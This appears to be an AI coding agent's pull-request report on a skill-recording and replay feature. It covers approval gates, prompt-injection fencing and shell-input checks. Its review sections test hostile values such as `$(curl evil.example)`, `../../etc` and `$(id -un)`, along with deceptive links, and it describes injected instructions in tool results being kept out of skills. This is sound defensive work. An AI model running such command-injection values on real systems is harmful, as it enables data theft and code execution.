# PR O report: Skill Recorder

Worktree `/home/user/wt/mizan-recorder`, branch `ccr-7b6d230e-z77qst-recorder` (from `cc0f68b`).
Not pushed, no PR (as briefed). main not fetched or merged.

Status: re-review should-fix items committed. Last SHA `0a4984f` (S1, S2 and the link note after
the ALLOW on `b7cfdb6`, section 11b); the full verification is the coordinator's. `forge verify --base origin/main` PASSed on `a846b4a`.

## 1. Commits
- `a8bc79f` feat(skills): Skill Recorder drafts, routes and replay (backend, tests, API reference)
- `a846b4a` feat(skills): review recorded skill drafts and save a run as a skill (Run records
  button, Skills → Drafts review screen, Playwright + axe, `MIZAN_SKILL_REPLAY`, docs, CHANGELOG,
  CLAUDE.md, D-0091)
- `b7cfdb6` fix(skills): decide replayed steps from filled arguments and keep scripture out of
  skills (the review's findings; section 11; D-0092..D-0095)
- `0a4984f` fix(skills): keep shell characters out of replayed commands and claim scripture only
  on a source match (the re-review's S1, S2 and link note; section 11b; D-0096..D-0100)

## 2. What a person can now do
- On Settings → Oversight, open one of their runs that finished well and press **Save as skill**.
  MIZAN writes a draft from what the run did (each tool call a step; the values they said become
  inputs; values an earlier step returned become "the result of step N"; every step that changes
  something says **Asks first**). A model only words the name, description and when to use it.
- Review the draft on **Skills → Drafts**: rename or relabel inputs, remove an input (its value is
  kept as written), remove a step, make a read step ask first, read the SKILL.md exactly as it will
  be saved, see an Amanah note when words aimed at the AI were found. **Save skill** makes it one of
  their skills (held until trusted if Amanah found something); **Delete draft** drops it.
- Later, ask for that skill with new values ("make the weekly report for April"): MIZAN runs the
  recorded steps again with no model call, asking before every change (even after an Always, held
  when nobody is watching). A failing step stops the replay and the agent finishes with the skill
  active and the reason; a request that leaves an input out goes to the agent with the skill active.
- A paired browser extension can send a recording (`POST /api/skills/recordings`) that becomes a
  draft the same way; the value typed into a field is never sent or kept, only the input's name.
- Erasing a chat erases the drafts made from its runs.

## 3. Tests added (each failed first)
`tests/test_skill_recorder.py` (25) and `tests/test_mahw.py::test_the_skill_drafts_from_the_chats_runs_go_too`.
Written before the code: the first run failed with `ImportError: cannot import name 'recorder'`
(no module), then each failed on its own assertion as the pieces landed. The Mahw test was checked
to fail with `KeyError: 'skill drafts'` with the `mahw.py` change stashed.
- three tool calls → three steps; person's words → parameters, results → references
  (`{"$":"result","step":1,"path":["results",0,"url"]}`), a repeated value → one parameter
- a changing step asks first even when the run was in Full auto; edits cannot turn that off
- an injected instruction in a tool result never reaches SKILL.md (steps after it not replayable)
- model prose checked by Amanah, an injected description not kept, a broken model keeps defaults
- a draft is not loadable (not in `/api/agent-skills`, no recipe) until saved
- drafts paged, owner only; another person's run and draft are 404 on every route
- stateless run offers nothing; `learning: off` refused (409 `learning_off`); no steps / still
  running refused; failed and harness steps left out
- a recording never keeps a typed value (model rejects `value`, route answers 422, store bytes
  scanned for the typed string)
- replay: new inputs, asks only before the write; a decline stops it; a failure at step 2 hands on
  with "step 2" in the guidance and is not retried; an unbindable input → loop with the skill; no
  approval context → no replay; an unrelated request untouched; a project allow rule does not skip
  asking first
- full route flow (create, list, patch, save, listed, `name_taken` 409, delete; `/api/skills/install`
  still 403 for a person)
- `frontend/src/features/skills/recorder.spec.ts` (6 vitest): argument wording, `canSave`,
  `changesFrom` (failed first on the description message case, fixed in the message)
- `frontend/e2e/skill-recorder.spec.ts` (3 tests × desktop + phone, axe on the review and the empty
  Drafts tab). First run: the axe scan failed on a pre-existing critical violation in the Skills
  page (`aria-required-parent`: its `role="tab"` buttons had no `tablist`); fixed in SkillsPage.
  Second run: the save test failed after Save with the page's error boundary ("Cannot read
  properties of undefined (reading 'length')"): the mock's `/api/agent-skills` row lacked the
  `files`/`diagnostics` the Agent skills panel reads (the real backend always sends them). Fixed
  in my mock block with full rows; third run 6 passed.

## 4. Checks
- `flock pytest.lock python3 -m pytest tests/test_skill_recorder.py tests/test_mahw.py
  tests/test_agent_skills.py tests/test_approval_categories.py tests/test_athar.py tests/test_itqan.py
  tests/test_katib.py tests/test_khatimah.py tests/test_rerun.py tests/test_unattended_approvals.py
  tests/test_api_reference.py tests/test_dynamic_tool_catalog.py tests/test_chat_sse.py
  tests/test_runtime_settings.py` → `333 passed in 63.26s`. With `MIZAN_DATA_DIR` unwritable (as CI):
  `1 failed, 332 passed`; the one is `test_chat_sse::test_workspace_selection_is_authorized_before_execution_and_bound_for_tools`,
  which fails the same way on main (not touched here).
- `ruff check backend/ tests/ scripts/` → `All checks passed!`; `ruff format --check` → `655 files already formatted`.
- `mypy backend/ --ignore-missing-imports` → `Success: no issues found in 375 source files`
  (after typing `answered: dict | None` in `athar.py`).
- `npx vitest run` → `Test Files 50 passed (50)`, `Tests 378 passed (378)`; `npm run test:utils` → exit 0.
- `npm run typecheck` → exit 0.
- `npm run lint` → exit 0, `oxlint --max-warnings 162` (no warning in a file of mine), `Raw palette
  colour classes: 1526 (allowed 1526)`.
- `flock build.lock npm run build` → `✓ built`, exit 0; `npm run size` → exit 0, entry `173.28 kB`
  of 190 kB, every budget under its limit.
- `flock e2e.lock npx playwright test -c playwright.cloud.config.ts e2e/skill-recorder.spec.ts`
  (ports 8783/4193) → `6 passed (30.0s)` (desktop + mobile, axe critical/serious = none).
- `forge precommit` → `✓ staged changes pass (19 file(s), warn)` for `a846b4a`
  (for `a8bc79f` after renaming a variable the secret scan read as a credential).
- `forge docs sync` → STALE flags only on generic words (`path`, `change`, file names); mentions
  added to `docs/oversight.md`, `docs/admin-settings.md`, `docs/agentic-coding.md`.
- `forge verify --base origin/main` (after `a846b4a`): the first run stopped at ForgeKit's default
  10-minute suite limit while other agents' suites shared the 4 CPUs (`"pytest -q" HUNG … in
  600000ms`, INCOMPLETE, not a failure). Rerun as earlier builders did with the documented budget,
  `MIZAN_DATA_DIR=<scratch dir> FORGE_VERIFY_TIMEOUT_MS=3600000 flock pytest.lock forge verify --base origin/main`:
  `tests: ✓ pass (pytest -q, npm test (frontend), npm test (vscode-extension))`, `packages: 3/3 covered
  (1 excluded)`, `symbols checked: 264`, provenance run `2b4084f3-2edf-4ea3-b512-2e13a17e2ae6`,
  **PASS**, exit 0. Its "possible hallucination" list is advisory: Python builtins and doc words,
  plus `Tadwin` (the feature's Arabic name, used in docs and the setting's label).
- `forge handoff` written (`.forge/state.md`, not committed).

## 5. Libraries
None added.

## 6. Decisions
D-0087 own draft store, D-0088 owner writes exempt from the admin gate on /api/skills,
D-0089 asking_first replay, D-0090 composed text as placeholders, D-0091 replay switches.

## 7. Security notes
- **Asked first.** Every replayed step that changes something asks the person in every mode,
  after an "Always" and past a project's allow rule (`approvals.asking_first()` read by
  `_mode_asks` in `agents/base.py`); held when unattended; with no approval context the replay
  does not start (the loop runs with the skill active). A decline stops the replay. The draft
  marks every non-read step `asks_first`; the review cannot turn that off (server-side check in
  `drafts.update` → `_changed`), it can only add asking to read steps. Each replayed call goes through
  `_execute_tool_safe`, so it gets its Sakk receipt, Izn, Waqf, Satr and the Katib record.
- **Fenced.** A draft is built from the Katib record, never by a model. Composed text and
  anything Amanah flags in a tool result become placeholders (`written`/`withheld`), so an
  injected instruction never reaches SKILL.md (test). Lisan (`skill_prose`) only words name,
  description and when-to-use from Amanah-fenced material; its output is Amanah-checked and
  dropped for defaults when flagged. Saving goes through `installer.write_skill`, which holds a
  skill Amanah finds something in until trusted. Outside text never chooses an action: the
  replay runs only the recorded tools, with arguments bound from the person's own words.
- **Not training data / consent.** A stateless run offers nothing; a `learning: off` run is
  refused (`learning_off`); the replay honours `MIZAN_REPLAY`/`learning: off` and never runs in a
  stateless chat (D-0091).
- **Typed values.** A browser recording's fill step names its input; a `value` field is refused
  (422, `extra="forbid"`), and the store was scanned in a test for the typed string.
- **Erased.** Drafts live in `private/<sha256(owner)>/skill_drafts.sqlite3`; Mahw erasing a chat
  erases the drafts made from its runs (`mahw.py`, test). Account deletion: see section 8 (PR C).
- **Charged and limited.** The prose call is a Lisan call bound to the person
  (`_skill_prose(user)`), so Iqtisad admits and charges it to them; drafts and recordings share the
  chat message limit per person (`_recorder_rate`, 429 with `Retry-After`). Lists are paged
  (`limit` ≤ 100); every draft route is owner only, 404 for anyone else; ids validated.
- Nothing logs a typed value, a token, or draft contents.

## 8. Changes needed in files other PRs own
- **PR B (chat), `frontend/src/components/ChatMessage.tsx` line ~828 and
  `frontend/src/features/chat/RunTimeline.tsx`:** pass the answer's run record into the timeline,
  `<RunTimeline activity={msg.activity} trace={trace} runRecord={msg.meta?.run_record} />`, add
  `runRecord?: string` to `RunTimeline`'s `Props`, and when it is set and the run finished
  without error show a small `variant="outline" size="sm"` button **Save as skill** that calls
  `createDraft(runRecord)` from `@/features/skills/recorder` (POST `/api/skills/drafts`
  `{run_id}`) and navigates to `/settings/skills?tab=drafts&draft=<draft.id>`; on error a toast
  "Not saved as a skill" with the server's `detail.message` (codes `not_complete`,
  `still_running`, `no_steps`, `learning_off`, `record_changed`, 404). Same wiring as
  `RunReplay` in `pages/RunRecords.tsx` (commit `a846b4a`).
- **PR C (accounts), `backend/security/erasure.py`:** account deletion must delete the file
  `agent_skills.drafts.path(owner)` (= `private/<sha256(owner)>/skill_drafts.sqlite3`, plus its
  `-wal`/`-shm` if present). If erasure already removes the whole `private/<sha256(owner)>/`
  folder, that covers it and nothing else is needed. Saved skills are ordinary user-scope skills
  (`agent_skills` user folder), erased with the person's skills.
- **PR M (extension), Record button:** send `POST /api/skills/recordings` with the paired
  device's credential, body
  `{"device_id": "<[A-Za-z0-9._:-]{1,128}>", "name": "<≤80 chars, optional>", "steps": [...]}`,
  1–40 steps, each one of `{"do":"goto","url":"https://…"}` (≤1990 chars, https only, the first
  step must be a goto), `{"do":"click","selector":"<1–300>","label":"<visible label 1–200>"}`,
  `{"do":"fill","selector":"…","label":"…","parameter":"<[a-z][a-z0-9_]{0,39}>"}` (the person
  names what they typed; never send the typed value: any extra field such as `value` is 422),
  `{"do":"press","key":"Enter|Tab|Escape|ArrowDown|ArrowUp|Space|Backspace"}`. Answer: the
  draft (`id`), to open at `/settings/skills?tab=drafts&draft=<id>`. The route today is
  `require_auth` (owner = the caller); PR M's device auth must resolve the device token to its
  owner before this route and check that `device_id` is that owner's paired device.

## 9. Owner-only steps
None. `MIZAN_SKILL_REPLAY` defaults to `on` (Settings → Developer → System settings to turn it off).

## 10. Next
- The chat entry point (PR B, section 8) and the extension's Record button (PR M).
- A recording replays through Shahid (`shahid_read`, then `shahid_submit` asked first when it
  clicked or pressed), so it needs the private runner. Shahid finds elements by visible label, so
  the recorded CSS selector is kept in the request contract but not used yet; a page whose label
  changed fails that step and hands on to the loop.
- Binding a skill's inputs from a request uses the same word rules as Athar/Hifz slots; a request
  that names inputs loosely goes to the loop with the skill active, which is the safe fallback.
- Memory note: the memory index holds a note asking to merge PRs when tests pass; this brief said
  not to push or open a PR, so it was not acted on.

## 11. Review fixes (`b7cfdb6`, review of `a846b4a`: BLOCK)

Each test below was run on `a846b4a`'s code (a `git archive` copy with the new test files):
18 new tests failed there, 26 passed (the 25 older recorder tests, and the attended "asks first"
test, which `a846b4a` already met because an attended gate asked). All 44 pass on `b7cfdb6`.
Tests in `tests/test_skill_replay_gate.py` (GATE) use a real `create_agent("general")` and its
`_execute_tool_checked`; only `_dispatch_tool` is patched, to record what would have run.

| Finding | What changed | Test(s), how each failed on `a846b4a` |
|---|---|---|
| 1. A read becomes a write, no one asked | `replay.run` fills each step's arguments, then reads its category with the live gate's `approvals.tool_category` (plus `_read_only_hint`/`_shell_reads_only` when a context is bound); the saved `asks_first` can only make a step stricter (`approvals.asking_first(every=)`, per step); no context: any `asks_first` step or non-read filled step hands on (`NO_ONE_TO_ASK`) before it runs. `recorder.SELECTOR_KEYS` (`action`, `profile`, `method`, `mode`, `verb`, `operation`, `op`, `subcommand`) stay the recorded literal | GATE `test_probe_1_an_action_word_stays_the_recorded_action` (`action` was `{"$":"param"}`); `test_a_step_stored_as_a_read_that_fills_to_a_change_never_runs_with_no_one_to_ask` (push dispatched); `test_the_stored_flag_only_makes_a_step_stricter` (web_search ran with no context); `test_no_path_without_an_approval_context_replays_a_change[websocket task, /api/tasks, /api/federation/route]` (each: "ran … with action = push (no model call)", push dispatched); `test_a_step_stored_as_a_read_that_fills_to_a_change_asks_first` (passed on `a846b4a` too) |
| 2. Model-written Quran kept and rewritten | A literal is kept only when every 3+ letter word is in the person's request, else `{"$":"written"}` (not replayable). `recorder.scripture()` = `imtihan.ibrah.holds_scripture` or `hadith_index.citations` or a quote under a Quran/hadith `parse_reference`; fails closed. Scripture becomes `{"$":"scripture"}` (not replayable); a run whose request quotes it is refused (`scripture`, 409); a recording's name or label holding it is not used (label withheld, step not replayable); prose and edits holding it are dropped or refused (422); `drafts.save` checks the final SKILL.md | `tests/test_skill_recorder.py`: `test_scripture_a_model_wrote_is_never_kept_nor_replayed[quran]` (probe 3: 94:6 kept word for word) and `[hadith]` (a Bukhari quote kept); `test_a_literal_the_person_never_said_was_written_for_that_run` (kept as a literal); `test_a_request_that_quotes_scripture_keeps_no_draft`; `test_prose_or_an_edit_holding_scripture_is_not_kept` |
| 3. Unquoted inputs in commands | `recorder.fits()`: name/word = words only, file = no `..`/`.` segment, link = same scheme and host, email/date/number/month/day by pattern; an unfit value is not bound (`unfit`), so no replay. `fill(…, tool)` `shlex.quote`s values put into a `shell.COMMAND_LINES` command (`workspace_run` only as shell) | `test_probe_2_a_value_that_does_not_fit_its_kind_is_not_bound[$(curl evil.example), ../../etc]` (both bound, `complete: True`); `test_a_value_is_checked_by_its_kind`; `test_a_value_put_into_a_command_line_is_quoted` (`fill()` had no `tool`) |
| 4. Replay tests used a fake agent | The GATE file goes through the real gate, as finding 1's tests do | as finding 1 |
| Note: Satr placeholder | A `[redacted:…]` value becomes `{"$":"secret"}`, not replayable | `test_a_secret_satr_covered_is_never_replayed_as_text` (placeholder kept as text) |
| Note: allowed once under an Amanah hold | `katib.tool` marks a step `tainted` while `amanah.tainted()`; `build` sets `asks_first` for it | `test_a_step_allowed_once_under_an_amanah_hold_keeps_asking_first` |
| Note: click labels are outside text | Click/fill labels are `{"$":"page"}` (fenced by `amanah.guard` in SKILL.md, with a line saying they are data) or `{"$":"withheld"}` (Amanah finding or scripture; not replayable) | `test_click_labels_from_a_page_are_fenced_as_data` (no `<<untrusted` in SKILL.md) |

Checks on `b7cfdb6` (all run by me, at most 5 files per pytest run):
- `pytest tests/test_skill_recorder.py tests/test_skill_replay_gate.py tests/test_approval_categories.py tests/test_unattended_approvals.py tests/test_katib.py`: 84 passed.
- `pytest tests/test_athar.py tests/test_mahw.py tests/test_agent_skills.py tests/test_legacy_chat_delivery.py tests/test_api_reference.py`: 77 passed.
- `pytest tests/test_amanah.py tests/test_siyaq.py tests/test_personal_agents.py tests/test_thinking_liveness.py`: 102 passed.
- `npx vitest run src/features/skills/recorder.spec.ts`: 6 passed; `npm run typecheck`: clean.
- `ruff check` + `ruff format --check` on the changed files: clean; `mypy` on the 5 changed backend
  modules: no error in them (the 46 it prints are in modules this change does not touch).
- `forge precommit`: staged changes pass (14 files). `forge docs sync`: only false positives (the
  word "replays", file paths named in other docs).

Other things the coordinator should know:
- Files touched outside PR O's own: `backend/security/approvals.py` (`asking_first(every=)`, the
  `_ask_every` ContextVar) and `backend/security/katib.py` (`tainted` on a tool step). Neither is
  owned by another PR. `CLAUDE.md` (the recorder line), `docs/agentic-coding.md` (3 lines).
- `tests/test_skill_recorder.py` WEEKLY request is now "… and save it in reports" (was "… save
  it"): the folder must be the person's own word under the own-words rule. No assertion changed.
  The link test now names the skill ("read page …") so it fails for the right reason.
- Known gap (D-0095, docs): a hadith quoted without naming its book ("The Prophet said: …",
  "Narrated Umar: …") or an ayah's English translation is not read as scripture by these
  detectors with Iqtibas off (as in tests). The own-words rule still makes model-written text
  `written`; only text the person typed into their own request would be kept.
- N1: on a path with no approval context the loop still runs (with the skill active and told not
  to run the changing steps); its own tool calls pass the gate as any request there does. That is
  unchanged behaviour of those paths, not a replay.
- Layer 2 (category check after filling) only matters for an older or hand-edited recipe that
  holds a selector as an input; drafts made now never do (D-0093).

### 11b. Should-fix items from the re-review of `b7cfdb6` (ALLOW), commit `0a4984f`

One commit, tests first: on `b7cfdb6`'s code the new and changed tests in
`tests/test_skill_recorder.py` failed 47 and passed 35 before any fix (each failure for the reason
named below); all 84 pass after it.

| Item | What changed | Test(s), how each failed on `b7cfdb6` |
|---|---|---|
| S1. Quoting escaped inside the command's own quotes (probe 6) | Structural: `recorder.inert(value)` bans every shell character (`$`, backtick, both quotes, backslash, `;&|<>(){}[]*?!~#`), control/format/line/paragraph/private/unassigned characters, any punctuation or symbol named like one (full-width `＄`, curly quotes), in the value and its NFKC form, and a leading `-`. `bind` marks a command-line input that is not inert `unfit`, so the request is handed to the loop before anything runs (`replay.run` says "cannot go into the recorded steps"). Where a value goes is read from the recorded command (`_scan`/`_places`): plain → `shlex.quote`d; inside the command's own `'…'`/`"…"` → as it is (it holds no quote, `$`, backtick or backslash); inside a here-document, `$(…)`, `${…}`, backticks, `$'…'`, `<(…)` or a comment → nowhere (unfit). `fill` checks again (param, result, text part) and raises `Unfillable`. A whole field a tool puts into its command (`recorder._COMPOSED`, equal to `shell.COMMAND_LINES`'s keys) is `shlex.quote`d too, so a whole-command input stays one word. `workspace_run` counts as a command line unless its recorded `language` is a plain other word; `language` joined `SELECTOR_KEYS` | `test_probe_6_a_value_inside_the_commands_own_quotes_is_not_bound[substitution, backticks]` (bound `complete`); `test_probe_6_is_handed_to_the_loop_and_an_honest_value_replays` (the hostile request ran `echo "'hello world $(id -un)'"`); `test_an_honest_value_with_spaces_and_arabic_replays_inside_the_quotes` (filled `echo "'good morning'"`, bash wrote the quotes); `test_the_same_value_unquoted_in_single_quotes_or_in_a_heredoc_is_refused[plain, single quotes]` + the heredoc recipe (bound and filled); `test_a_shell_character_in_any_unicode_form_keeps_a_value_out` ×25 (no `inert`); `test_words_spaces_and_arabic_letters_may_go_into_a_command`; `test_a_result_with_a_shell_character_is_not_put_into_a_command`; `test_a_language_that_is_not_plain_text_counts_as_a_command_line`; `test_a_whole_value_in_a_command_line_stays_one_word`; `test_a_value_put_into_a_command_line_is_quoted` (now expects `Unfillable` for `$(curl evil.example)`, stricter) |
| S2. Everyday Arabic refused as scripture | `recorder.reading(text)` → (match, read). A match only against the source: `Quotes.passage` over the editions Iqtibas reads (4+ words in order), an Iqtibas span, the Uthmani ayahs in Lughah's `quote.tsv` seeds (4-word runs), or `hadith_index.citations` (a quote under one of the six books' names). `imtihan.ibrah.holds_scripture` is no longer used here (its Arabic-run rule flagged 3 of 3 everyday requests). Every refusal names the match ("This request quotes the Quran, 94:6"; drafts' edit and save messages too). Unread Arabic (no editions, `MIZAN_IQTIBAS=off`, the check failing): nothing is claimed, nothing kept as written: the person's own words as they said them become a `word` input (note `UNCHECKED_INPUT`, no example in the SKILL.md), anything else `{"$":"written","unchecked":true}` (note `UNCHECKED`, the exact sentence asked for); prose defaults, a recording's name and page labels follow the same rule; edits typing such words (description, when, label, keep-instead) are refused 422 `unchecked` with a plain message. The draft carries `notes`, shown on Skills → Drafts (`role="note"`) | `test_an_everyday_arabic_request_saves_a_draft[3]` (409 "quotes the Quran or a hadith"); `test_with_the_quran_text_read_an_everyday_arabic_request_keeps_its_words[3]`; `test_an_ayah_the_quran_check_could_not_read_is_written_afresh_and_said_so`; `test_the_detector_names_what_the_source_holds`; `test_an_ayah_in_lughahs_seed_sample_is_matched_without_the_editions`; `test_a_page_label_the_quran_check_could_not_read_is_not_replayed`; `test_an_arabic_edit_the_quran_check_could_not_read_is_not_kept`; the three older scripture tests now run with the Quran text read (`quran_source` fixture: Fihris's test editions + 94:5-6 through `iqtibas.build`, as `test_sidq.py` does), assertions unchanged, plus the named match; probe 3 still holds (rerun below). Frontend `recorder.spec.ts`: the unchecked placeholder (failed first) |
| Note: link host, port, userinfo (probe 5) | `fits` for a link compares scheme, host (casefolded) and port (443/80 when unwritten) and refuses any `@` in the netloc | `test_probe_5_a_link_keeps_the_recorded_host_and_port_and_names_no_one` (`:8443` and `user@` links bound) |

Checks on the new commit (all run by me, at most 5 files per pytest run, `MIZAN_DATA_DIR` in the
scratchpad):
- `pytest tests/test_skill_replay_gate.py tests/test_approval_categories.py tests/test_unattended_approvals.py tests/test_katib.py tests/test_skill_recorder.py`: 131 passed (the recorder file alone: 84).
- `pytest tests/test_agent_skills.py tests/test_imtihan_ibrah.py tests/test_athar.py tests/test_mahw.py tests/test_api_reference.py`: 89 passed.
- Probes rerun (`oprobe/probe5.py`, `probe6.py`, `probe3.py`, with the backend on `PYTHONPATH`): probe 6 binds neither hostile value (`complete: False`), so nothing runs; probe 5's `$(curl …)`, backtick and escaped-quote requests are handed on (`None`), `Kar‮achi` and the `:8443`/`user:pw@`/`evil.test@`/`example.org.evil.test` links are `unfit`; probe 3's ayah is `{"$":"written","chars":28,"unchecked":true}` and the SKILL.md holds none of it.
- `npx vitest run src/features/skills`: 6 passed; `npm run typecheck`: clean; `npm run lint`: passes (colour ratchet 1526 of 1526).
- `ruff check` + `ruff format --check` on the changed files: clean; `mypy` on recorder/drafts/replay: no error in them (the 46 printed are in untouched modules).
- D-0096..D-0100 recorded with `forge decide`.

For the reviewer:
- Hadith: a quote under one of the six books' names (`hadith_index.citations`) counts as a positive
  match because the text gives itself as that book's hadith; the refusal says "words given as a
  hadith of Sahih al-Bukhari", which is what the text claims, not a check of the narration. Say if
  you want that path removed (then such text is kept only under the own-words rule).
- Arabic words typed into a description, when-to-use or label while the Quran text is unread are
  refused (`unchecked`), not kept: the draft still saves; only that edit waits. In production the
  editions are read at startup, so this is the fallback path.
- Still limited only by the ban: a single word given where the recorded command had a word of the
  person's (the program in "run make", an argument of `bash -c "…"` or `xargs`). Such a step's
  category is read from the filled command, so a change asks first, and the shell floor applies.
- Short Arabic page labels in a recording are written afresh (not replayed) while the editions are
  unread.
